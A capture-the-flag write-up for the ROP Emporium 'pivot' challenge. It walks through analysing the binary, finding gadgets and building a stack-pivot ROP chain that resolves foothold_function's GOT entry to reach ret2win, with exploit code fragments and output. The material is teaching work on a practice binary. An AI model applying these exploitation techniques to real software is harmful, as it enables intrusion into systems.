# pivot

The [pivot](https://ropemporium.com/challenge/pivot.html) challenge looks like a
big step up in difficulty. From the description it is clear that I will need to
learn to stack pivot. It also sounds like we'll need an information leak to
overcome ASLR. These are techniques I am aware of in an academic sense, but I
have no experience applying them.

The six previous challenges only required the exploitation of a single buffer
overflow. This one prompts the user for input twice.

```sh
$ ./pivot
pivot by ROP Emporium
x86_64

Call ret2win() from libpivot
The Old Gods kindly bestow upon you a place to pivot: 0x7ffff77fef10
Send a ROP chain now and it will land there
> Hello
Thank you!

Now please send your stack smash
> Hola
Thank you!

Exiting
```

Running the program through `strace` clears up how much space we have to work
with:

```sh
$ strace ./pivot
execve("./pivot", ["./pivot"], 0x7fffffffb6b0 /* 121 vars */) = 0

<-- output truncated -->

write(1, "The Old Gods kindly bestow upon "..., 69The Old Gods kindly bestow upon you a place to pivot: 0x7ffff77fef10
) = 69
write(1, "Send a ROP chain now and it will"..., 43Send a ROP chain now and it will land there) = 43
write(1, "\n", 1
)                       = 1
write(1, "> ", 2> )                       = 2
read(0AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAa
, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"..., 256) = 183
write(1, "Thank you!\n", 11Thank you!
)            = 11
write(1, "\n", 1
)                       = 1
write(1, "Now please send your stack smash", 32Now please send your stack smash) = 32
write(1, "\n", 1
)                       = 1
write(1, "> ", 2> )                       = 2
read(0BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
, "BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB"..., 64) = 64
write(1, "Thank you!", 10Thank you!)              = 10
write(1, "\n", 1
)                       = 1
--- SIGSEGV {si_signo=SIGSEGV, si_code=SI_KERNEL, si_addr=NULL} ---
+++ killed by SIGSEGV (core dumped) +++
Segmentation fault         (core dumped) strace ./pivot
```

The first read accepts 256 bytes and the second just 64.

Reading the hints the binary prints to `stdout`, my working assumption is that
at the first prompt we are not to attempt to gain execution; rather, we'll feed
a ROP chain that is within bounds that we'll pivot to later. Then at the second
prompt we'll leverage a buffer overflow vulnerability to inject a smaller ROP
chain that -- by means I have yet to learn -- will execute the chain we've
stashed away.

## Investigating the Low-Hanging Fruit

### Verify ASLR

```sh
$ cat /proc/sys/kernel/randomize_va_space
2
```

ASLR is fully enabled on my machine. When an exploit is run outside of `gdb`,
protections are not artificially disabled. I re-ran the `./pivot` binary a few
times and found the pivot address was consistently `0x7ffff77fef10`.

### Checksec

```sh
$ checksec pivot
[*] '/home/------/rop_emporium_all_challenges/07_pivot/pivot'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
```

```sh
$ checksec libpivot.so
[*] '/home/------/rop_emporium_all_challenges/07_pivot/libpivot.so'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

The shared object `libpivot.so` necessarily has PIE enabled.

### Strings in `.rodata`

```sh
$ rabin2 -z pivot
nth paddr      vaddr      len size section type  string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x00000a58 0x00400a58 21  22   .rodata ascii pivot by ROP Emporium
1   0x00000a6e 0x00400a6e 7   8    .rodata ascii x86_64\n
2   0x00000a78 0x00400a78 39  40   .rodata ascii Failed to request space for pivot stack
3   0x00000aa0 0x00400aa0 8   9    .rodata ascii \nExiting
4   0x00000aa9 0x00400aa9 28  29   .rodata ascii Call ret2win() from libpivot
5   0x00000ac8 0x00400ac8 57  58   .rodata ascii The Old Gods kindly bestow upon you a place to pivot: %p\n
6   0x00000b08 0x00400b08 43  44   .rodata ascii Send a ROP chain now and it will land there
7   0x00000b37 0x00400b37 11  12   .rodata ascii Thank you!\n
8   0x00000b48 0x00400b48 32  33   .rodata ascii Now please send your stack smash
9   0x00000b69 0x00400b69 10  11   .rodata ascii Thank you!
```

### Disassembly

Interesting snippets found with `objdump -M intel -d pivot | less`.

```sh
00000000004008f1 <pwnme>:

  <-- The first call to read() -->
  40094c:       48 8b 45 d8             mov    rax,QWORD PTR [rbp-0x28]
  400950:       ba 00 01 00 00          mov    edx,0x100
  400955:       48 89 c6                mov    rsi,rax
  400958:       bf 00 00 00 00          mov    edi,0x0
  40095d:       e8 ae fd ff ff          call   400710 <read@plt>


  <-- The second call to read() -->
  400985:       48 8d 45 e0             lea    rax,[rbp-0x20]
  400989:       ba 40 00 00 00          mov    edx,0x40
  40098e:       48 89 c6                mov    rsi,rax
  400991:       bf 00 00 00 00          mov    edi,0x0
  400996:       e8 75 fd ff ff          call   400710 <read@plt>

```

According to `man 2 read`, the function signature for glibc's `read` syscall
wrapper is:

> ssize_t read(int fd, void *buf, size_t count);

Consequently, in preparation for the `call`, the file descriptor goes into
`rdi`, the buffer into `rsi`, and the size into `rdx`. The `mov    edi,0x0`
informs us that the `fd` is 0, i.e. `stdin`. The `count` parameters are 256
(0x100) and 64 (0x40), respectively, matching what we learned from `strace`.

```sh
00000000004009a8 <uselessFunction>:
  4009a8:       55                      push   rbp
  4009a9:       48 89 e5                mov    rbp,rsp
  4009ac:       e8 6f fd ff ff          call   400720 <foothold_function@plt>
  4009b1:       bf 01 00 00 00          mov    edi,0x1
  4009b6:       e8 95 fd ff ff          call   400750 <exit@plt>

00000000004009bb <usefulGadgets>:
  4009bb:       58                      pop    rax
  4009bc:       c3                      ret
  4009bd:       48 94                   xchg   rsp,rax
  4009bf:       c3                      ret
  4009c0:       48 8b 00                mov    rax,QWORD PTR [rax]
  4009c3:       c3                      ret
  4009c4:       48 01 e8                add    rax,rbp
  4009c7:       c3                      ret
  4009c8:       0f 1f 84 00 00 00 00    nop    DWORD PTR [rax+rax*1+0x0]
  4009cf:       00
```

The `uselessFunction` gives us a mechanism to call `foothold_function`.

The gadgets within `usefulGadgets` are nice ones -- single instructions each
followed by a `ret` -- that will let us:

1. Place an arbitrary value into `rax`.

2. Exchange the contents of `rsp` and `rax`.

3. Load a QWORD that `rax` points to into `rax` itself.

4. Add `rbp` to `rax`.

Those first two, I suspect, are the mechanism for the stack pivot.

Pointing `objdump` to `libpivot.so` yields other useful information:

```sh
000000000000096a <foothold_function>:
 96a:   55                      push   rbp
 96b:   48 89 e5                mov    rbp,rsp
 96e:   48 8d 3d ab 01 00 00    lea    rdi,[rip+0x1ab]        # b20 <_fini+0xc>
 975:   e8 b6 fe ff ff          call   830 <puts@plt>
 97a:   90                      nop
 97b:   5d                      pop    rbp
 97c:   c3                      ret
```

The `foothold_function()` uses RIP-relative addressing to pass a string as the
parameter to `puts()`.

```sh
0000000000000a81 <ret2win>:
 a81:   55                      push   rbp
 a82:   48 89 e5                mov    rbp,rsp
 a85:   48 83 ec 40             sub    rsp,0x40
 a89:   64 48 8b 04 25 28 00    mov    rax,QWORD PTR fs:0x28
 a90:   00 00
 a92:   48 89 45 f8             mov    QWORD PTR [rbp-0x8],rax
 a96:   31 c0                   xor    eax,eax
 a98:   48 c7 45 c8 00 00 00    mov    QWORD PTR [rbp-0x38],0x0
 a9f:   00
 aa0:   48 8d 35 df 00 00 00    lea    rsi,[rip+0xdf]        # b86 <_fini+0x72>
 aa7:   48 8d 3d da 00 00 00    lea    rdi,[rip+0xda]        # b88 <_fini+0x74>
 aae:   e8 ad fd ff ff          call   860 <fopen@plt>
 ab3:   48 89 45 c8             mov    QWORD PTR [rbp-0x38],rax
 ab7:   48 83 7d c8 00          cmp    QWORD PTR [rbp-0x38],0x0
 abc:   75 16                   jne    ad4 <ret2win+0x53>
 abe:   48 8d 3d cc 00 00 00    lea    rdi,[rip+0xcc]        # b91 <_fini+0x7d>
 ac5:   e8 66 fd ff ff          call   830 <puts@plt>
 aca:   bf 01 00 00 00          mov    edi,0x1
 acf:   e8 9c fd ff ff          call   870 <exit@plt>
 ad4:   48 8b 55 c8             mov    rdx,QWORD PTR [rbp-0x38]
 ad8:   48 8d 45 d0             lea    rax,[rbp-0x30]
 adc:   be 21 00 00 00          mov    esi,0x21
 ae1:   48 89 c7                mov    rdi,rax
 ae4:   e8 67 fd ff ff          call   850 <fgets@plt>
 ae9:   48 8d 45 d0             lea    rax,[rbp-0x30]
 aed:   48 89 c7                mov    rdi,rax
 af0:   e8 3b fd ff ff          call   830 <puts@plt>
 af5:   48 8b 45 c8             mov    rax,QWORD PTR [rbp-0x38]
 af9:   48 89 c7                mov    rdi,rax
 afc:   e8 3f fd ff ff          call   840 <fclose@plt>
 b01:   48 c7 45 c8 00 00 00    mov    QWORD PTR [rbp-0x38],0x0
 b08:   00
 b09:   bf 00 00 00 00          mov    edi,0x0
 b0e:   e8 5d fd ff ff          call   870 <exit@plt>
```

The `ret2win()` function calls `fopen()`, `fgets()`, `puts()`, and `fclose()`.
Quite likely it is opening "flag.txt" and printing its contents.

## Beginning the Exploit

The offset to the return pointer following the buffer overflow vulnerability in
`pwnme` may well be the usual 40. We will still attempt to verify the offset.

As in a previous writeup, I got garbage results with `pwn cyclic` and reverted
back to the `dmesg` technique.

```sh
$ sudo dmesg -C
[sudo] password for ------:
$ ./pivot
pivot by ROP Emporium
x86_64

Call ret2win() from libpivot
The Old Gods kindly bestow upon you a place to pivot: 0x75eab71fef10
Send a ROP chain now and it will land there
> Hello
Thank you!

Now please send your stack smash
> AAAAAAAAAABBBBBBBBBBCCCCCCCCCCDDDDDDDDDDXXXXX
Thank you!
Segmentation fault (core dumped)
$ dmesg -t
dmesg: read kernel buffer failed: Operation not permitted
$ sudo !!
sudo dmesg -t
show_signal_msg: 4 callbacks suppressed
pivot[6328]: segfault at a5858585858 ip 00000a5858585858 sp 00007ffd974c6dc0 error 14 likely on CPU 4 (core 4, socket 0)
Code: Unable to access opcode bytes at 0xa585858582e.
```

Exactly five "X" (0x58) bytes in the Instruction Pointer confirm the offset is
still 40. That leaves only 24 bytes (64 - 40) for the little chain that
redirects execution to the big chain. That sounds like exactly enough for two
64-bit gadget addresses plus one 64-bit operand assuming one of the gadgets
contains a `pop`.

### Phase One - The Pivot

We'll try this: (1) feed the first `read()` a placeholder of 256 bytes of "A"
that presumably get stored at `0x7ffff77fef10`; (2) for the second `read()`,
try pivoting to that address with the `pop rax` and `xchg rsp, rax` gadgets.

These were my placeholder chain and pivot chain:

```python
def rop_chain():
    """Build a ROP chain to exploit pivot."""
    return b"A" * 256 # Temporary filler


def pivot_chain():
    """Build a small ROP chain to pivot to the big chain."""
    offset = 40

    leaked_addr = p64(0x7ffff77fef10)
    pop_rax = p64(0x4009bb)
    xchg_rsp_rax = p64(0x4009bd)

    return b"X" * offset + pop_rax + leaked_addr + xchg_rsp_rax
```

I set a breakpoint on the `pop rax` instruction with `break *0x4009bb`,
verified the "AAA..." placeholder in `gdb` with `x/16gx 0x7ffff77fef10`, and
stepped through the pivot chain until it segfaulted at the `ret` instruction in
the final gadget. I'm not confident that this is correct, but it seems to be.

### Phase Two - Spelunking for `ret2win`

With a potentially correct pivot in place, next comes the major functionality.

The challenge description includes some very specific hints:

> The ret2win() function in the libpivot shared object isn't imported, but that
> doesn't mean you can't call it using ROP! You'll need to find the .got.plt
> entry of foothold_function() and add the offset of ret2win() to it to resolve
> its actual address. Notice that foothold_function() isn't called during normal
> program flow, you'll have to call it first to update its .got.plt entry.

My intentions were off the mark. Since `uselessFunction` calls `exit` after
`foothold_function`, I was going to avoid calling it lest the program terminate
before the ROP chain accomplishes its task. However, the hint makes it explicit
that **we need to call `foothold_function`** to populate its `.got.plt` entry.

#### Offset to `ret2win`

Running my old friend `objdump -M intel -d libpivot.so | less` and scrolling, I
found that `foothold_function` is in the `.text` section of the shared object
at 0x96a (2410) and `ret2win` is at 0xa81 (2689). Thus, if we can get the
address of `foothold_function()` after it gets resolved and add 279 (2689 -
2410), we'll defeat ASLR and know where `ret2win()` lives at runtime.

There is a cool-looking gadget, `mov rax, qword ptr [rax]; ret;` at `0x4009c0`.
Perhaps we can use that to fetch the resolved `.got.plt` entry for
`foothold_function`. Previously I found the address of its PLT stub, but not
knowing where to get the GOT offset, I asked Google how to "inspect the got/plt
with binutils". It suggested `readelf -rW ./your_binary`.

```sh
$ readelf -rW pivot

Relocation section '.rela.dyn' at offset 0x580 contains 3 entries:
    Offset             Info             Type               Symbol's Value  Symbol's Name + Addend
0000000000600ff0  0000000600000006 R_X86_64_GLOB_DAT      0000000000000000 __libc_start_main@GLIBC_2.2.5 + 0
0000000000600ff8  0000000700000006 R_X86_64_GLOB_DAT      0000000000000000 __gmon_start__ + 0
0000000000601070  0000000c00000005 R_X86_64_COPY          0000000000601070 stdout@GLIBC_2.2.5 + 0

Relocation section '.rela.plt' at offset 0x5c8 contains 9 entries:
    Offset             Info             Type               Symbol's Value  Symbol's Name + Addend
0000000000601018  0000000100000007 R_X86_64_JUMP_SLOT     0000000000000000 free@GLIBC_2.2.5 + 0
0000000000601020  0000000200000007 R_X86_64_JUMP_SLOT     0000000000000000 puts@GLIBC_2.2.5 + 0
0000000000601028  0000000300000007 R_X86_64_JUMP_SLOT     0000000000000000 printf@GLIBC_2.2.5 + 0
0000000000601030  0000000400000007 R_X86_64_JUMP_SLOT     0000000000000000 memset@GLIBC_2.2.5 + 0
0000000000601038  0000000500000007 R_X86_64_JUMP_SLOT     0000000000000000 read@GLIBC_2.2.5 + 0
0000000000601040  0000000800000007 R_X86_64_JUMP_SLOT     0000000000000000 foothold_function + 0
0000000000601048  0000000900000007 R_X86_64_JUMP_SLOT     0000000000000000 malloc@GLIBC_2.2.5 + 0
0000000000601050  0000000a00000007 R_X86_64_JUMP_SLOT     0000000000000000 setvbuf@GLIBC_2.2.5 + 0
0000000000601058  0000000b00000007 R_X86_64_JUMP_SLOT     0000000000000000 exit@GLIBC_2.2.5 + 0
```

So, after symbol resolution, I think `0x601040` will contain the address of
`foothold_function()` in the shared library. Do we also have gadgets to add 279
to `rax` so we can reach `ret2win()`? Scrolling again through the output of
`ropper -f pivot`, I see:

```sh
0x00000000004009c4: add rax, rbp; ret;
```

and

```sh
0x00000000004007c8: pop rbp; ret;
```

This should suffice, so I'll flesh out the ROP chain...

## Bringing it to Completion

The `TL/DR;` version of `def rop_chain():` looked like this:

```python
    return (
        # Call foothold_function() via PLT so it gets resolved
        pop_rax + foothold_plt + call_rax +
        # Place .GOT.PLT address of foothold_function into RAX
        pop_rax + foothold_got +
        # Place offset to ret2win into RBP and add it to RAX
        pop_rbp + offset_to_ret2win + add_rax_rbp +
        # Call ret2win
        call_rax
    )
```

It segfaulted. Running it through a debugger, I saw that `foothold_function()`
was called and its `.got.plt` entry was resolved. Then after the function call
completed, instead of placing the updated address into `rax`, we went elsewhere
(0x601040?) and crashed. I was puzzled to see `add rsp, 8` in `gdb` before the
`ret` after `call rax`, so I took a fresh look at `ropper` output:

```sh
0x00000000004006b0: call rax;
0x00000000004006b0: call rax; add rsp, 8; ret;
```

My eyes had completely missed that `call rax` was not a clean gadget followed
immediately by a `ret`; it first added 8 to the stack pointer. This wouldn't
matter if it were our final `call rax` because we would snatch the flag before
the segfault. Here, however, we need for execution to continue unabated.

Looking at `ropper` gadgets again, I couldn't find one to `sub rsp, 8` without
adding back the 8 before returning. I tried a couple of fixes that -- while they
didn't work -- had interesting results:

1. Adding a `ret` between `call rax` and `pop rax` led to segfaulting in
`register_tm_clones()`.

2. Replacing that simple `ret` with `nop; leave; ret` *almost* fixed the ROP
chain. We added 0x117 (279) *directly* to 0x601040, but we failed to
dereference the address first with the `mov rax,QWORD PTR [rax]` gadget.

Well, that's interesting. While tweaking portions of the writeup above, I
realized that my ROP chain left out this gadget entirely:

```python
    mov_rax_ptr = p64(0x4009c0)     # mov rax,QWORD PTR [rax]
```

---

After adding the critical gadget back in, I got the flag. My `exploit.py` was
still pretty messy though, not something I would want an employer, client, or
student to read.

- I'll do some rudimentary linting and type checking, with no further comment.

- Another sloppy thing that bothers me is that I hardcoded the leaked address
*0x7ffff77fef10*. It worked, apparently, because it was unaffected by ASLR, but
a better approach would be to fetch that address dynamically. PwnTools n00b that
I am, I turned to YouTube and found an appropriate technique in
[Pwntools Guide - Getting Started and Small Mistakes to avoid](https://www.youtube.com/watch?v=HUHeqqrx_iA&t=458s) by Luke Perez at about 7:38.

The final exploit in action:

```sh
$ python3 exploit.py
[*] '/home/------/rop_emporium_all_challenges/07_pivot/pivot'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[+] Starting local process './pivot': pid 19615
[*] ROP Chain Length: 88
[*] Pivot Chain Length: 64
[*] Switching to interactive mode
[*] Process './pivot' stopped with exit code 0 (pid 19615)
Thank you!
foothold_function(): Check out my .got.plt entry to gain a foothold into libpivot
ROPE{a_placeholder_32byte_flag!}
[*] Got EOF while reading in interactive
$
```

### Corrigenda

I don't cite LLMs for catching spelling errors in a writeup any more than I
would credit *MS Word*'s built-in spellcheck when I wrote papers in college.
However, when I fed `writeup.md` and `exploit.py` into Gemini for proofreading,
it found two technical errors of mine that are worth acknowledging:

1. The extra `ret` I added (line 22 of `exploit.py`) to fix the stack didn't
work because the instruction was executed; rather, it worked because it filled
the slot that `add rsp, 8` hopped over. Eight junk bytes would have had the
same effect.

2. ASLR should have had an effect on some high order bytes of the deliberately
leaked address. Although I verified ASLR was on by checking that
`/proc/sys/kernel/randomize_va_space` was 2, the `nix` environment turned it
off:

    ```sh
    $ setarch --show
    PER_LINUX (ADDR_NO_RANDOMIZE)
    ```

    Gemini provided a one-liner fix for `flake.nix`. After that I verified that
    ASLR indeed changed the leaked address and my exploit still worked with
    actual ASLR in place.
